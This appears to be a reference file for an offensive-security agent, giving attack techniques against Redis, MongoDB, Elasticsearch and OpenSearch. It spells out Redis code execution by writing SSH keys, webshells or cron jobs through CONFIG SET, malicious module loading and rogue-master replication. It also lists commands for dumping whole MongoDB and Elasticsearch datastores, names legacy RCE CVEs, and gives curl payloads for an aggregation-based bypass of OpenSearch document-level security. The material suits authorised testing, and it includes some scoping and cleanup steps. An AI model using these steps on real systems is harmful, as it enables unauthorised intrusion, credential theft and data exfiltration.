# Databases — Redis, MongoDB, Elasticsearch & OpenSearch

Unauthenticated-access abuse and RCE for Redis (RDB writes, MODULE LOAD, rogue-master replication), MongoDB keyspace dumping, Elasticsearch index exfil and legacy script RCE, hidden documents of an OpenSearch index behind a restricted role.

## Redis

Port 6379, frequently **unauthenticated** (bound to `0.0.0.0` with no
`requirepass`). If `redis-cli -h $TARGET` answers `INFO`, you have full
read/write over the keyspace and its on-disk RDB file.

```bash
redis-cli -h $TARGET INFO                            # version, role, persistence
redis-cli -h $TARGET CONFIG GET dir                  # where an RDB save would land
```

**RCE from an unauth/writable Redis** (all abuse `CONFIG SET dir` +
`dbfilename` to write the RDB to an attacker-chosen path):
- **SSH key** — `dir=/root/.ssh`, `dbfilename=authorized_keys`, `SET x
  "<pubkey>"`, `SAVE`.
- **Webshell** — point `dir` at a web root, save an RDB named `shell.php`/etc.
- **Cron** — write an RDB into `/var/spool/cron/crontabs/root` containing a job.
- **Module load** — `MODULE LOAD` a malicious `.so` (`system.exec`) — the
  cleanest RCE on modern Redis.
- **Rogue-master replication** — `SLAVEOF` an attacker master serving a
  malicious module (redis-rogue-server / RedisModules-ExecuteCommand).

Authenticated but low-priv, or RCE not needed? Loot cached sessions, JWTs, and
credentials straight from the keyspace (`SCAN`; `KEYS *` holds up a busy server). Writable, and an application reads it:
which session, cache or queue key it deserializes → `skill_ref('web-injection-ssrf', 'schemes-escalation')` § A writable
Redis.

## MongoDB

Port 27017. Legacy/default deployments bind to all interfaces with no auth —
connect and read the whole datastore.

```bash
nmap -p27017 --script mongodb-info,mongodb-databases $TARGET
mongosh --host $TARGET                                # operator-provisioned; without it the NSE dump above covers enumeration
> show dbs ; use <db> ; show collections ; db.<coll>.find().limit(20)
```

No auth → dump every collection (credentials, tokens, PII).
If auth is on, brute common creds; older builds also expose the HTTP status
interface on 28017. Post-ex is data theft — MongoDB has no native command
execution.

## Elasticsearch

Port 9200 (REST/JSON), often unauthenticated on internal networks. Read =
full index exfiltration.

```bash
curl $TARGET:9200/                                    # version fingerprint
curl $TARGET:9200/_cat/indices?v                      # list indices + sizes
curl "$TARGET:9200/_all/_search?pretty&size=100"      # dump documents
```

Unauth → exfiltrate all indexed data. Version-gated RCE on legacy builds:
CVE-2015-1427 (Groovy sandbox bypass) and CVE-2014-3120 (MVEL) via a `_search`
`script` field — check the version banner first. A Kibana front end on 5601
(and its own CVEs, e.g. CVE-2019-7609 for RCE) frequently sits alongside.

## OpenSearch: an aggregation that reads past document-level security

**Assumption:** the document-level security (DLS) query of a role, which filters the hits of a search, also bounds what an aggregation of that search computes.

**Signal:** an OpenSearch cluster or an Amazon OpenSearch Service domain with the security plugin, and a login whose role sees only some documents of an index: per tenant, department or owner. `GET /_plugins/_security/authinfo` names the login's roles; the role's `dls` query is the administrator's to show.

**Test** (reads only). Take a marker: a value of a `keyword` field that stands in one document this role must not see, given by the owner. Written by a second test account it is a `state-change` of its own: gate and `record_cleanup` first, deleted afterwards. Without one a count proves nothing. The same login sends all four:

```bash
S='https://<HOST>:9200/<INDEX>/_search?size=0&track_total_hits=true&filter_path=hits.total,aggregations,error.reason'
J='Content-Type: application/json'                  # the login stands in the netrc file, under loot/
# control 1, the hits: 0
curl -sk --netrc-file <NETRC> -H "$J" "$S" -d '{"query":{"term":{"<FIELD>":"<MARKER>"}}}'
# control 2, an ordinary aggregation: doc_count 0
curl -sk --netrc-file <NETRC> -H "$J" "$S" -d '{"aggs":{"m":{"filter":{"term":{"<FIELD>":"<MARKER>"}}}}}'
# a: the same count under `global`
curl -sk --netrc-file <NETRC> -H "$J" "$S" -d '{"aggs":{"all":{"global":{},"aggs":{"m":{"filter":{"term":{"<FIELD>":"<MARKER>"}}}}}}}'
# b: the empty buckets of a `terms` that stands below another aggregation
curl -sk --netrc-file <NETRC> -H "$J" "$S" -d '{"aggs":{"f":{"filter":{"match_all":{}},"aggs":{"v":{"terms":{"field":"<FIELD>","min_doc_count":0,"include":["<MARKER>"]}}}}}}'
```

**Proof:** both controls 0, and `a` counts the marker (`"m":{"doc_count":1}`) or `b` returns it as a key with `doc_count` 0. Send `a` once more with a value that stands nowhere: 0. That contents come too is shown on the marker's document alone, by `"aggs":{"h":{"top_hits":{"size":1,"_source":["<FIELD>"]}}}` inside `m`. `multi_terms` with `min_doc_count` 0 is a third shape of the same fault.

**Not it:**
- `global aggregations are not supported when DLS is activated`, or the same sentence on `min_doc_count 0`: the plugin refuses the shape. It is a sure sign that the role has a DLS query. An older build refuses the second at the top level only, so send `b` as written.
- `global` larger than `hits.total` in a request that has a `query`: that aggregation leaves the query out by design.
- A key with `doc_count` 0 whose document was deleted: the index keeps the term for a while. Have the marker's document confirmed as present.
- A role without DLS, a second role that opens the index, a field hidden by field-level security, a cluster that asks for no login.

**Siblings:** an application that adds its own tenant filter as the `query` and passes the caller's `aggs` on. There `global` steps out of the filter on any version, on Elasticsearch too: `skill_ref('web-injection-sqli', 'sqlite-nosql')` § Elasticsearch / OpenSearch.

**Next:** the fix is a plugin or service-software update; no setting closes it, so until then the index is for those who may read all of it. What the hidden documents hold is shown by the marker, never by a dump: `references/data-impact.md`.
